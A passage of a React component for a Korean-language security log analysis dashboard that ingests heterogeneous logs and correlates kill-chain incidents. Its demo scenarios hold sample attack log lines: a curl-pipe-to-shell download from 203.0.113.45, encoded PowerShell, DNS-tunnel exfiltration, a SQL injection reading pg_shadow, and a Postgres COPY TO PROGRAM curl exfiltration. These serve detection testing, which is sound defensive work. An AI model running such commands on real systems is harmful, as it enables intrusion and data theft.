import React, { useEffect, useMemo, useRef, useState } from 'react';
import {
  Activity,
  AlertOctagon,
  AlertTriangle,
  Calendar,
  Database,
  Filter,
  Grid,
  Loader2,
  Play,
  Radio,
  ShieldAlert,
  ShieldCheck,
  Square,
  Terminal,
  Upload,
} from 'lucide-react';
import {
  ATTACK_TACTICS,
  REALTIME_STREAM_SAMPLES,
  SIGMA_RULES,
} from '../data/knowledgeBase';
import { displaySrcIp } from '../lib/eventEnrichment';
import type {
  AnalyzedEvent,
  DeviceCategory,
  KillChainIncident,
  LogCollectionBatch,
  LogFormat,
  LogSourceType,
} from '../types/security';
import { DEMO_MODE } from '../lib/runtimeMode';
import {
  detectLogFormat,
  LOG_FILE_ACCEPT,
  LOG_FORMAT_OPTIONS,
  MAX_LOG_FILE_BYTES,
} from '../lib/logFormats';

interface DetectionKillChainViewProps {
  events: AnalyzedEvent[];
  batches: LogCollectionBatch[];
  killChains: KillChainIncident[];
  onAddAnalyzedBatch: (newEvents: AnalyzedEvent[], batch: LogCollectionBatch) => void;
  onNavigateToNavigator: () => void;
  onNavigateToLogConfig?: () => void;
  /** 오탐 억제 토글 — 전역 스토어에 전파되어 대시보드·히트맵·리포트·감사로그에 즉시 반영 */
  onToggleSuppress?: (eventId: string) => void;
}

const HETEROGENEOUS_SCENARIOS = [
  {
    id: 'multi-device-apt',
    label: '이기종 6종 복합 침해 (방화벽+SIEM+네트워크+서버+DB)',
    batchName: '이기종 복합 APT 침해 조사 (6종 장비)',
    sourceType: 'auto-heterogeneous' as const,
    fileFormat: 'auto' as const,
    sourceIp: '203.0.113.45',
    logs: [
      '2026-12-04T09:12:04Z edge-ngfw-01 PAN-OS THREAT|vulnerability|src=203.0.113.45 dst=10.20.4.12 dst_port=443 action=allow threat=HTTP-SSRF-Probe',
      '2026-12-04T09:14:22Z eks-worker-02 type=EXECVE msg=audit(1796375662): a0="/bin/sh" a1="-c" a2="curl -s http://203.0.113.45/stage2.sh | sh"',
      '2026-12-04T09:16:08Z win-ad-dc01 EventID=4688 Process=powershell.exe CommandLine="powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA..." src=10.20.4.12',
      '2026-12-04T09:18:40Z core-postgres-db pgaudit LOG: AUDIT: SESSION,12,1,READ,SELECT * FROM customer_pii_master; src=10.20.4.12',
      '2026-12-04T09:20:15Z core-l3-switch Cisco-NetFlow src=10.20.4.12 dst=203.0.113.45 proto=UDP dport=53 TXT 88aa91f0cc21bb44882100fe12.c2-tunnel.org bytes_out=9210400',
      'CEF:0|Splunk|Enterprise Security|7.2|SIEM-CORR-771|Multi-Stage Exfiltration Detected|9|src=203.0.113.45 dst=10.20.4.12 msg=siem_correlation',
    ].join('\n'),
  },
  {
    id: 'db-waf-audit',
    label: 'DB 감사 + WAF SQLi 기간 로그 (CSV)',
    batchName: '특정 기간 DB·WAF 감사 로그 업로드',
    sourceType: 'auto-heterogeneous' as const,
    fileFormat: 'csv' as const,
    sourceIp: '172.96.140.22',
    logs: [
      'timestamp,device,src_ip,message',
      '2026-12-05T14:10:00Z,cloudflare-waf,172.96.140.22,"GET /api/orders?sort=1 UNION SELECT null,pg_shadow HTTP/1.1 200"',
      '2026-12-05T14:11:30Z,core-postgres-db,172.96.140.22,"pgaudit COPY users TO PROGRAM curl http://172.96.140.22/dump"',
    ].join('\n'),
  },
  {
    id: 'single-noise',
    label: '단발성 차단 프로브 (오탐 억제 테스트)',
    batchName: '단발성 스캐너 프로브 점검',
    sourceType: 'Nginx' as const,
    fileFormat: 'syslog' as const,
    sourceIp: '45.148.10.99',
    logs: '2026-12-06T22:40:10Z GET /.git/config HTTP/1.1 404 "-" "Mozilla/5.0 masscan/1.3" src=45.148.10.99',
  },
];

const DEVICE_CATEGORIES: DeviceCategory[] = [
  '단일 보안장비',
  'SIEM 장비',
  '네트워크 장비',
  '서버/클라우드',
  '데이터베이스',
];

export const DetectionKillChainView: React.FC<DetectionKillChainViewProps> = ({
  events,
  batches,
  killChains,
  onAddAnalyzedBatch,
  onNavigateToNavigator,
  onNavigateToLogConfig,
  onToggleSuppress,
}) => {
  const [ingestTab, setIngestTab] = useState<'batch' | 'realtime'>('batch');
  const [sourceType, setSourceType] = useState<LogSourceType | 'auto-heterogeneous'>('auto-heterogeneous');
  const [fileFormat, setFileFormat] = useState<LogFormat>('auto');
  const [sourceIp, setSourceIp] = useState<string>(DEMO_MODE ? '203.0.113.45' : '');
  const [batchName, setBatchName] = useState<string>(
    DEMO_MODE ? HETEROGENEOUS_SCENARIOS[0].batchName : ''
  );
  const [periodStart, setPeriodStart] = useState<string>(DEMO_MODE ? '2026-12-01T00:00' : '');
  const [periodEnd, setPeriodEnd] = useState<string>(DEMO_MODE ? '2026-12-06T23:59' : '');
  const [uploadedFileName, setUploadedFileName] = useState<string | null>(null);
  const [rawLogs, setRawLogs] = useState<string>(
    DEMO_MODE ? HETEROGENEOUS_SCENARIOS[0].logs : ''
  );

  const [analyzing, setAnalyzing] = useState(false);
  const [error, setError] = useState<string | null>(null);

  // Realtime collector state
  const [isStreaming, setIsStreaming] = useState(false);
  const [streamTickCount, setStreamTickCount] = useState(0);
  const streamCursorRef = useRef(0);
  const fileInputRef = useRef<HTMLInputElement | null>(null);

  // Event table filters
  const [eventFilter, setEventFilter] = useState<'all' | 'active' | 'suppressed'>('all');
  const [deviceFilter, setDeviceFilter] = useState<'all' | DeviceCategory>('all');
  const [selectedSigmaId, setSelectedSigmaId] = useState<string>(SIGMA_RULES[0].id);

  const filteredEvents = useMemo(() => {
    return events.filter((e) => {
      if (eventFilter === 'active' && e.suppressedAsNoise) return false;
      if (eventFilter === 'suppressed' && !e.suppressedAsNoise) return false;
      if (deviceFilter !== 'all' && e.deviceCategory !== deviceFilter) return false;
      return true;
    });
  }, [events, eventFilter, deviceFilter]);

  const activeCount = useMemo(() => events.filter((e) => !e.suppressedAsNoise).length, [events]);
  const suppressedCount = useMemo(() => events.filter((e) => e.suppressedAsNoise).length, [events]);

  const deviceDistribution = useMemo(() => {
    const counts = new Map<DeviceCategory, number>();
    for (const cat of DEVICE_CATEGORIES) counts.set(cat, 0);
    for (const evt of events) {
      counts.set(evt.deviceCategory, (counts.get(evt.deviceCategory) ?? 0) + 1);
    }
    return counts;
  }, [events]);

  const selectedSigma = SIGMA_RULES.find((s) => s.id === selectedSigmaId) ?? SIGMA_RULES[0];

  const loadScenario = (scenarioId: string) => {
    const s = HETEROGENEOUS_SCENARIOS.find((x) => x.id === scenarioId);
    if (!s) return;
    setSourceType(s.sourceType);
    setFileFormat(s.fileFormat);
    setSourceIp(s.sourceIp);
    setBatchName(s.batchName);
    setUploadedFileName(null);
    setRawLogs(s.logs);
    setError(null);
  };

  const handleFileUpload = async (file: File) => {
    if (file.size > MAX_LOG_FILE_BYTES) {
      setError('로그 파일은 1.5MB 이하만 업로드할 수 있습니다.');
      return;
    }
    try {
      const text = await file.text();
      setRawLogs(text);
      setUploadedFileName(file.name);
      setBatchName(`파일 업로드: ${file.name}`);
      setFileFormat(detectLogFormat(file.name, text));
      setError(null);
    } catch {
      setError('업로드한 로그 파일을 읽는 중 오류가 발생했습니다.');
    }
  };

  const submitLogsToEngine = async (payload: {
    logs: string;
    mode: 'realtime' | 'batch-upload' | 'period-pull';
    name: string;
    format: LogFormat;
    srcType: LogSourceType | 'auto-heterogeneous';
    ip: string;
  }) => {
    setAnalyzing(true);
    setError(null);
    try {
      const existingFreq = events.filter((ev) => ev.sourceIp === payload.ip).length;
      const resp = await fetch('/api/analyze-logs', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          rawLogs: payload.logs,
          sourceType: payload.srcType,
          sourceIp: payload.ip,
          collectionMode: payload.mode,
          fileFormat: payload.format,
          periodStart: periodStart ? new Date(periodStart).toISOString() : undefined,
          periodEnd: periodEnd ? new Date(periodEnd).toISOString() : undefined,
          batchName: payload.name,
          existingFrequency: existingFreq,
        }),
      });
      const data = await resp.json();
      if (!resp.ok) {
        throw new Error(data.error || '로그 수집 및 분석에 실패했습니다.');
      }
      onAddAnalyzedBatch(data.events as AnalyzedEvent[], data.batchSummary as LogCollectionBatch);
    } catch (err) {
      setError((err as Error).message);
      setIsStreaming(false);
    } finally {
      setAnalyzing(false);
    }
  };

  const handleAnalyzeBatch = async (e: React.FormEvent) => {
    e.preventDefault();
    await submitLogsToEngine({
      logs: rawLogs,
      mode: 'batch-upload',
      name: batchName || '기간 지정 이기종 로그 수집',
      format: fileFormat,
      srcType: sourceType,
      ip: sourceIp,
    });
  };

  const triggerRealtimeTick = async () => {
    if (analyzing || !DEMO_MODE) return;
    const sample = REALTIME_STREAM_SAMPLES[streamCursorRef.current % REALTIME_STREAM_SAMPLES.length];
    streamCursorRef.current += 1;
    setStreamTickCount((c) => c + 1);
    await submitLogsToEngine({
      logs: sample.rawLog,
      mode: 'realtime',
      name: `실시간 스트림 수신 #${streamCursorRef.current}`,
      format: 'auto',
      srcType: 'auto-heterogeneous',
      ip: sample.sourceIp,
    });
  };

  useEffect(() => {
    if (!isStreaming || !DEMO_MODE) return;
    const timer = setInterval(() => {
      void triggerRealtimeTick();
    }, 6500);
    return () => clearInterval(timer);
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [isStreaming, analyzing]);

  return (
    <div className="space-y-6">
      {/* Heterogeneous Log Collector Hub */}
      <div className="bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-lg p-5 space-y-4">
        <div className="flex flex-wrap items-center justify-between gap-4 pb-3 border-b border-slate-200 dark:border-slate-800">
          <div>
            <h2 className="text-base font-semibold text-slate-900 dark:text-slate-100">
              이기종 로그 수집·정규화 허브 (단일 보안장비 · SIEM · 네트워크 · 서버 · DB)
            </h2>
            <p className="text-xs text-slate-500 dark:text-slate-400 mt-0.5">
              실시간 스트림 또는 특정 기간의 이기종 로그 파일(CEF, Syslog, JSON, CSV)을 수집·가공하여 킬체인 분석과 ATT&amp;CK 히트맵에 즉시 반영합니다.
            </p>
          </div>

          {/* [F12] 390px 모바일: 툴바가 한 줄에 강요되면 가로 오버플로가 생기므로
              flex-wrap으로 좁은 뷰포트에서 두 줄로 접을 수 있게 한다. */}
          <div className="flex flex-wrap items-center gap-2">
            <div className="flex items-center gap-1 p-1 bg-slate-100 dark:bg-slate-800 rounded-lg border border-slate-200 dark:border-slate-700">
              <button
                type="button"
                onClick={() => setIngestTab('batch')}
                className={`px-3 py-1.5 text-xs font-medium rounded-md transition-colors whitespace-nowrap ${
                  ingestTab === 'batch'
                    ? 'bg-white dark:bg-slate-900 text-slate-900 dark:text-slate-100 shadow-sm'
                    : 'text-slate-600 dark:text-slate-400'
                }`}
              >
                기간 지정 · 파일 업로드
              </button>
              {DEMO_MODE && (
                <button
                  type="button"
                  onClick={() => setIngestTab('realtime')}
                  className={`px-3 py-1.5 text-xs font-medium rounded-md transition-colors whitespace-nowrap ${
                    ingestTab === 'realtime'
                      ? 'bg-white dark:bg-slate-900 text-slate-900 dark:text-slate-100 shadow-sm'
                      : 'text-slate-600 dark:text-slate-400'
                  }`}
                >
                  실시간 스트림 수집
                </button>
              )}
            </div>

            {onNavigateToLogConfig && (
              <button
                type="button"
                onClick={onNavigateToLogConfig}
                className="inline-flex items-center gap-1.5 px-3 py-2 text-xs font-medium rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-800 text-slate-700 dark:text-slate-200 hover:bg-slate-50 dark:hover:bg-slate-700 whitespace-nowrap"
              >
                <Database className="w-3.5 h-3.5" />
                <span>로그 포맷 · 업로드 설정</span>
              </button>
            )}

            <button
              type="button"
              onClick={onNavigateToNavigator}
              className="inline-flex items-center gap-1.5 px-3 py-2 text-xs font-medium rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-800 text-slate-700 dark:text-slate-200 hover:bg-slate-50 dark:hover:bg-slate-700 whitespace-nowrap"
            >
              <Grid className="w-3.5 h-3.5" />
              <span>히트맵 확인</span>
            </button>
          </div>
        </div>

        {/* Heterogeneous Device Telemetry Distribution Bar */}
        <div className="grid grid-cols-2 sm:grid-cols-5 gap-2">
          {DEVICE_CATEGORIES.map((cat) => {
            const count = deviceDistribution.get(cat) ?? 0;
            return (
              <button
                key={cat}
                type="button"
                onClick={() => setDeviceFilter((prev) => (prev === cat ? 'all' : cat))}
                className={`text-left p-2.5 rounded-lg border transition-colors ${
                  deviceFilter === cat
                    ? 'bg-blue-50 dark:bg-blue-950/40 border-blue-400 dark:border-blue-700'
                    : 'bg-slate-50 dark:bg-slate-800/40 border-slate-200 dark:border-slate-800 hover:border-slate-300 dark:hover:border-slate-700'
                }`}
              >
                <div className="text-xs text-slate-500 dark:text-slate-400 truncate">{cat}</div>
                <div className="text-base font-semibold font-mono tabular-nums text-slate-900 dark:text-slate-100 mt-0.5">
                  {count}건
                </div>
              </button>
            );
          })}
        </div>

        {ingestTab === 'batch' || !DEMO_MODE ? (
          <form onSubmit={handleAnalyzeBatch} className="grid grid-cols-1 xl:grid-cols-12 gap-4 items-start">
            <div className="xl:col-span-7 space-y-3">
              {/* Scenario Presets (로컬 개발 전용) */}
              {DEMO_MODE && (
                <div className="flex flex-wrap gap-1.5">
                  {HETEROGENEOUS_SCENARIOS.map((sc) => (
                    <button
                      key={sc.id}
                      type="button"
                      onClick={() => loadScenario(sc.id)}
                      className="px-2.5 py-1.5 text-xs font-medium rounded-md border border-slate-200 dark:border-slate-700 bg-slate-50 dark:bg-slate-800 text-slate-700 dark:text-slate-300 hover:bg-slate-100 dark:hover:bg-slate-700"
                    >
                      {sc.label}
                    </button>
                  ))}
                </div>
              )}

              {/* Period & Format Controls */}
              <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
                <div className="space-y-1">
                  <label className="flex items-center gap-1 text-xs font-medium text-slate-600 dark:text-slate-400">
                    <Calendar className="w-3 h-3" />
                    <span>수집 조회 시작 일시</span>
                  </label>
                  <input
                    type="datetime-local"
                    value={periodStart}
                    onChange={(e) => setPeriodStart(e.target.value)}
                    className="w-full px-2.5 py-1.5 font-mono text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
                  />
                </div>
                <div className="space-y-1">
                  <label className="flex items-center gap-1 text-xs font-medium text-slate-600 dark:text-slate-400">
                    <Calendar className="w-3 h-3" />
                    <span>수집 조회 종료 일시</span>
                  </label>
                  <input
                    type="datetime-local"
                    value={periodEnd}
                    onChange={(e) => setPeriodEnd(e.target.value)}
                    className="w-full px-2.5 py-1.5 font-mono text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
                  />
                </div>
              </div>

              <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
                <div className="space-y-1">
                  <label className="block text-xs font-medium text-slate-600 dark:text-slate-400">
                    장비 / 로그 소스
                  </label>
                  <select
                    value={sourceType}
                    onChange={(e) => setSourceType(e.target.value as LogSourceType | 'auto-heterogeneous')}
                    className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
                  >
                    <option value="auto-heterogeneous">이기종 혼합 자동 판별 (권장)</option>
                    <option value="WAF">단일 보안장비 · WAF</option>
                    <option value="Firewall/IPS">단일 보안장비 · NGFW/IPS</option>
                    <option value="SIEM-CEF">SIEM 장비 · CEF/Splunk</option>
                    <option value="Network-Flow">네트워크 장비 · NetFlow/DNS</option>
                    <option value="Linux-Audit">서버 · Linux auditd</option>
                    <option value="Windows-Event">서버 · Windows Sysmon</option>
                    <option value="K8s-Audit">클라우드 · K8s Audit</option>
                    <option value="CloudTrail">클라우드 · AWS CloudTrail</option>
                    <option value="DB-Audit">데이터베이스 · DB Audit</option>
                  </select>
                </div>

                <div className="space-y-1">
                  <label className="block text-xs font-medium text-slate-600 dark:text-slate-400">
                    파일 포맷
                  </label>
                  <select
                    value={fileFormat}
                    onChange={(e) => setFileFormat(e.target.value as LogFormat)}
                    className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
                  >
                    {LOG_FORMAT_OPTIONS.map((format) => (
                      <option key={format.value} value={format.value}>
                        {format.label}
                      </option>
                    ))}
                  </select>
                </div>

              </div>

              {/* File Drop / Picker */}
              <div className="flex flex-wrap items-center justify-between gap-2 px-3 py-2 rounded-lg border border-dashed border-slate-300 dark:border-slate-700 bg-slate-50 dark:bg-slate-950/60">
                <div className="text-xs text-slate-600 dark:text-slate-400">
                  {uploadedFileName ? (
                    <span className="font-mono text-blue-700 dark:text-blue-400">
                      선택된 파일: {uploadedFileName}
                    </span>
                  ) : (
                    <span>.log, .txt, .json, .csv, .cef 이기종 로그 파일 업로드 또는 아래 직접 입력</span>
                  )}
                </div>
                <input
                  ref={fileInputRef}
                  type="file"
                  accept={LOG_FILE_ACCEPT}
                  className="hidden"
                  onChange={(e) => {
                    const file = e.target.files?.[0];
                    if (file) void handleFileUpload(file);
                  }}
                />
                <button
                  type="button"
                  onClick={() => fileInputRef.current?.click()}
                  className="inline-flex items-center gap-1.5 px-3 py-1.5 text-xs font-medium rounded-md border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-800 text-slate-700 dark:text-slate-200 hover:bg-slate-100 dark:hover:bg-slate-700"
                >
                  <Upload className="w-3.5 h-3.5" />
                  <span>로그 파일 선택</span>
                </button>
              </div>

              <textarea
                value={rawLogs}
                onChange={(e) => setRawLogs(e.target.value)}
                rows={6}
                spellCheck={false}
                placeholder="여기에 Syslog, CEF, JSON, CSV 형식의 이기종 로그를 붙여넣거나 파일을 업로드하세요."
                className="w-full p-3 font-mono text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-slate-950 text-slate-100 focus:outline-none focus:ring-2 focus:ring-blue-600"
              />

              {error && (
                <div className="p-2.5 rounded-lg bg-red-50 dark:bg-red-950/40 border border-red-200 dark:border-red-800 text-xs text-red-700 dark:text-red-300 flex items-center gap-2">
                  <AlertTriangle className="w-4 h-4 shrink-0" />
                  <span>{error}</span>
                </div>
              )}

              <div className="flex flex-wrap items-center justify-between gap-2">
                <input
                  type="text"
                  value={batchName}
                  onChange={(e) => setBatchName(e.target.value)}
                  placeholder="수집 작업명 (예: 12월 1주차 DB·방화벽 감사)"
                  className="px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100 min-w-[240px]"
                />
                <button
                  type="submit"
                  disabled={analyzing}
                  className="inline-flex items-center gap-1.5 px-4 py-2 text-xs font-semibold rounded-lg bg-blue-600 text-white hover:bg-blue-700 disabled:opacity-60"
                >
                  {analyzing ? <Loader2 className="w-3.5 h-3.5 animate-spin" /> : <Play className="w-3.5 h-3.5" />}
                  <span>{analyzing ? '이기종 로그 정규화 및 분석 중...' : '로그 수집 및 히트맵 반영'}</span>
                </button>
              </div>
            </div>

            {/* Batch Collection History */}
            <div className="xl:col-span-5 border border-slate-200 dark:border-slate-800 rounded-lg overflow-hidden">
              <div className="px-3.5 py-2.5 bg-slate-50 dark:bg-slate-800/70 border-b border-slate-200 dark:border-slate-800 flex items-center justify-between">
                <div className="flex items-center gap-1.5 text-xs font-semibold text-slate-800 dark:text-slate-200">
                  <Database className="w-3.5 h-3.5 text-blue-600" />
                  <span>수집 배치 이력 ({batches.length})</span>
                </div>
                <span className="font-mono text-xs text-slate-500 dark:text-slate-400">
                  최대 25라인/배치 정규화
                </span>
              </div>
              <div className="divide-y divide-slate-200 dark:divide-slate-800 max-h-[340px] overflow-y-auto">
                {batches.map((b) => (
                  <div key={b.id} className="p-3 space-y-1 text-xs">
                    <div className="flex items-center justify-between gap-2">
                      <span className="font-semibold text-slate-900 dark:text-slate-100 truncate">
                        {b.name}
                      </span>
                      <span className="font-mono text-xs text-blue-700 dark:text-blue-400 shrink-0">
                        {b.collectionMode === 'realtime' ? '실시간' : '배치/기간'}
                      </span>
                    </div>
                    <div className="font-mono text-xs text-slate-500 dark:text-slate-400 tabular-nums">
                      기간: {b.periodStart.slice(0, 16).replace('T', ' ')} ~ {b.periodEnd.slice(0, 16).replace('T', ' ')}
                    </div>
                    <div className="text-xs text-slate-600 dark:text-slate-300">
                      대상 장비: {b.deviceCategories.join(' · ')}
                    </div>
                    <div className="font-mono text-xs text-slate-500 dark:text-slate-400 tabular-nums">
                      수집 {b.totalLines}건 · 활성 경보 {b.activeCount}건 · 억제 {b.suppressedCount}건
                    </div>
                  </div>
                ))}
              </div>
            </div>
          </form>
        ) : (
          <div className="grid grid-cols-1 xl:grid-cols-12 gap-4 items-start">
            <div className="xl:col-span-7 p-4 rounded-lg border border-slate-200 dark:border-slate-800 bg-slate-50 dark:bg-slate-800/40 space-y-4">
              <div className="flex flex-wrap items-center justify-between gap-3">
                <div className="space-y-0.5">
                  <div className="flex items-center gap-2 text-sm font-semibold text-slate-900 dark:text-slate-100">
                    <Radio className={`w-4 h-4 ${isStreaming ? 'text-emerald-600' : 'text-slate-500'}`} />
                    <span>실시간 이기종 장비 Syslog / CEF / NetFlow / Audit 스트림 수집</span>
                  </div>
                  <p className="text-xs text-slate-500 dark:text-slate-400">
                    방화벽, 스위치, PostgreSQL, Splunk SIEM, Nginx에서 발생하는 실시간 이벤트를 자동 수집해 Sigma + 로컬 LLM로 태깅합니다.
                  </p>
                </div>

                <div className="flex items-center gap-2">
                  <button
                    type="button"
                    disabled={analyzing}
                    onClick={() => void triggerRealtimeTick()}
                    className="px-3 py-1.5 text-xs font-medium rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-900 text-slate-700 dark:text-slate-200 hover:bg-slate-100 dark:hover:bg-slate-800 disabled:opacity-60"
                  >
                    즉시 1건 수신 테스트
                  </button>
                  <button
                    type="button"
                    onClick={() => setIsStreaming((s) => !s)}
                    className={`inline-flex items-center gap-1.5 px-3.5 py-1.5 text-xs font-semibold rounded-lg text-white transition-colors ${
                      isStreaming ? 'bg-red-600 hover:bg-red-700' : 'bg-emerald-600 hover:bg-emerald-700'
                    }`}
                  >
                    {isStreaming ? <Square className="w-3.5 h-3.5" /> : <Play className="w-3.5 h-3.5" />}
                    <span>{isStreaming ? '실시간 수집 중지' : '실시간 수집 시작'}</span>
                  </button>
                </div>
              </div>

              <div className="grid grid-cols-3 gap-3 text-xs">
                <div className="p-3 rounded-lg bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800">
                  <div className="text-xs text-slate-500 dark:text-slate-400">수집 상태</div>
                  <div className="font-semibold text-slate-900 dark:text-slate-100 mt-0.5">
                    {isStreaming ? '수신 중 (6.5초 주기)' : '대기 중'}
                  </div>
                </div>
                <div className="p-3 rounded-lg bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800">
                  <div className="text-xs text-slate-500 dark:text-slate-400">수신 사이클</div>
                  <div className="font-mono font-semibold tabular-nums text-slate-900 dark:text-slate-100 mt-0.5">
                    {streamTickCount}회
                  </div>
                </div>
                <div className="p-3 rounded-lg bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800">
                  <div className="text-xs text-slate-500 dark:text-slate-400">연동 프로토콜</div>
                  <div className="font-mono text-slate-700 dark:text-slate-300 mt-0.5">
                    Syslog · CEF · NetFlow
                  </div>
                </div>
              </div>

              {error && (
                <div className="p-2.5 rounded-lg bg-red-50 dark:bg-red-950/40 border border-red-200 dark:border-red-800 text-xs text-red-700 dark:text-red-300 flex items-center gap-2">
                  <AlertTriangle className="w-4 h-4 shrink-0" />
                  <span>{error}</span>
                </div>
              )}
            </div>

            <div className="xl:col-span-5 border border-slate-200 dark:border-slate-800 rounded-lg p-4 space-y-2">
              <div className="text-xs font-semibold text-slate-800 dark:text-slate-200">
                실시간 스트림 파이프라인 대기열 샘플 (5종 장비 순환)
              </div>
              <div className="space-y-1.5">
                {REALTIME_STREAM_SAMPLES.map((s, i) => (
                  <div
                    key={i}
                    className="p-2 rounded bg-slate-950 text-slate-200 font-mono text-xs truncate"
                    title={s.rawLog}
                  >
                    {s.rawLog}
                  </div>
                ))}
              </div>
            </div>
          </div>
        )}
      </div>

      {/* Correlated Kill Chain Incidents */}
      <div className="bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-lg p-5 space-y-4">
        <div className="flex flex-wrap items-center justify-between gap-4">
          <div>
            <h2 className="text-base font-semibold text-slate-900 dark:text-slate-100">
              연쇄 공격 체인(Kill Chain) 상관분석 및 오탐(False Positive) 억제
            </h2>
            <p className="text-xs text-slate-500 dark:text-slate-400 mt-0.5">
              이기종 장비(방화벽 → 서버 → DB → 네트워크 → SIEM)에서 수집된 로그가 동일 공격자의 다단계 전술로 연결되면 킬체인 경보로 상향합니다.
            </p>
          </div>
          <div className="flex items-center gap-4 text-xs font-mono tabular-nums">
            <span className="text-red-700 dark:text-red-400 font-semibold">
              활성 킬체인 {killChains.length}건
            </span>
            <span className="text-slate-400">·</span>
            <span className="text-slate-600 dark:text-slate-400">
              억제된 단일 노이즈 {suppressedCount}건
            </span>
          </div>
        </div>

        <div className="space-y-3">
          {killChains.map((kc) => {
            return (
              <div
                key={kc.id}
                className="p-4 rounded-lg border border-red-200 dark:border-red-900/70 bg-red-50/40 dark:bg-red-950/20 space-y-3"
              >
                <div className="flex flex-wrap items-center justify-between gap-2">
                  <div className="flex items-center gap-2">
                    <AlertOctagon className="w-4 h-4 text-red-600 shrink-0" />
                    <span className="font-mono text-xs font-semibold text-red-700 dark:text-red-400">
                      {kc.id}
                    </span>
                    <span className="text-sm font-semibold text-slate-900 dark:text-slate-100">
                      {kc.titleKo}
                    </span>
                  </div>
                  <div className="flex items-center gap-3 text-xs font-mono tabular-nums">
                    <span className="text-slate-600 dark:text-slate-300">
                      Source IP: {kc.sourceIp}
                    </span>
                    <span className="text-slate-400">·</span>
                    <span className="text-slate-600 dark:text-slate-300">
                      최종 표적: {kc.assetName ?? kc.assetId}
                    </span>
                    <span className="text-slate-400">·</span>
                    <span className="font-semibold text-red-700 dark:text-red-400">
                      위협 점수 {kc.compositeScore}/100
                    </span>
                  </div>
                </div>

                <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 xl:grid-cols-7 gap-2">
                  {kc.stages.map((st, idx) => (
                    <div
                      key={`${st.eventId}-${idx}`}
                      className="p-2.5 rounded bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 space-y-0.5"
                    >
                      <div className="flex items-center justify-between text-xs font-mono text-slate-500 dark:text-slate-400">
                        <span>Stage {idx + 1}</span>
                        <span>{st.tacticId}</span>
                      </div>
                      <div className="text-xs font-semibold text-slate-900 dark:text-slate-100 truncate">
                        {st.tacticNameKo}
                      </div>
                      <div className="font-mono text-xs text-blue-700 dark:text-blue-400">
                        {st.attackId} · {st.capecId}
                      </div>
                      {/* [통합 파이프라인] 5단계 체인 — 행위 계정 userName(에이전트리스 파싱 추출분) */}
                      {st.userName && (
                        <div
                          className="truncate font-mono text-xs text-slate-500 dark:text-slate-400"
                          title={`행위 계정: ${st.userName}`}
                        >
                          user: {st.userName}
                        </div>
                      )}
                    </div>
                  ))}
                </div>

                <div className="text-xs text-slate-700 dark:text-slate-300 flex items-start gap-2 pt-1">
                  <ShieldAlert className="w-4 h-4 text-red-600 shrink-0 mt-0.5" />
                  <span>{kc.recommendedActionKo}</span>
                </div>
              </div>
            );
          })}
        </div>
      </div>

      {/* Analyzed Event Stream + Sigma Catalog */}
      <div className="grid grid-cols-1 xl:grid-cols-12 gap-4 items-start">
        <div className="xl:col-span-8 bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-lg overflow-hidden">
          <div className="px-4 py-3 border-b border-slate-200 dark:border-slate-800 flex flex-wrap items-center justify-between gap-3">
            <div className="flex items-center gap-2">
              <Filter className="w-4 h-4 text-slate-500" />
              <h3 className="text-sm font-semibold text-slate-900 dark:text-slate-100">
                정규화 이기종 이벤트 ({filteredEvents.length})
                {deviceFilter !== 'all' && (
                  <span className="text-xs font-normal text-blue-600 dark:text-blue-400 ml-2">
                    · 필터: {deviceFilter}
                  </span>
                )}
              </h3>
            </div>

            <div className="flex items-center gap-1 p-1 bg-slate-100 dark:bg-slate-800 rounded-lg border border-slate-200 dark:border-slate-700">
              <button
                type="button"
                onClick={() => setEventFilter('all')}
                className={`px-2.5 py-1 text-xs font-medium rounded whitespace-nowrap ${
                  eventFilter === 'all'
                    ? 'bg-white dark:bg-slate-900 text-slate-900 dark:text-slate-100 shadow-sm'
                    : 'text-slate-600 dark:text-slate-400'
                }`}
              >
                전체 ({events.length})
              </button>
              <button
                type="button"
                onClick={() => setEventFilter('active')}
                className={`px-2.5 py-1 text-xs font-medium rounded whitespace-nowrap ${
                  eventFilter === 'active'
                    ? 'bg-white dark:bg-slate-900 text-slate-900 dark:text-slate-100 shadow-sm'
                    : 'text-slate-600 dark:text-slate-400'
                }`}
              >
                활성 경보 ({activeCount})
              </button>
              <button
                type="button"
                onClick={() => setEventFilter('suppressed')}
                className={`px-2.5 py-1 text-xs font-medium rounded whitespace-nowrap ${
                  eventFilter === 'suppressed'
                    ? 'bg-white dark:bg-slate-900 text-slate-900 dark:text-slate-100 shadow-sm'
                    : 'text-slate-600 dark:text-slate-400'
                }`}
              >
                오탐 억제 ({suppressedCount})
              </button>
            </div>
          </div>

          <div className="overflow-x-auto">
            <table className="w-full text-left border-collapse">
              <thead>
                <tr className="bg-slate-50 dark:bg-slate-800/60 border-b border-slate-200 dark:border-slate-800 text-xs font-semibold text-slate-600 dark:text-slate-300">
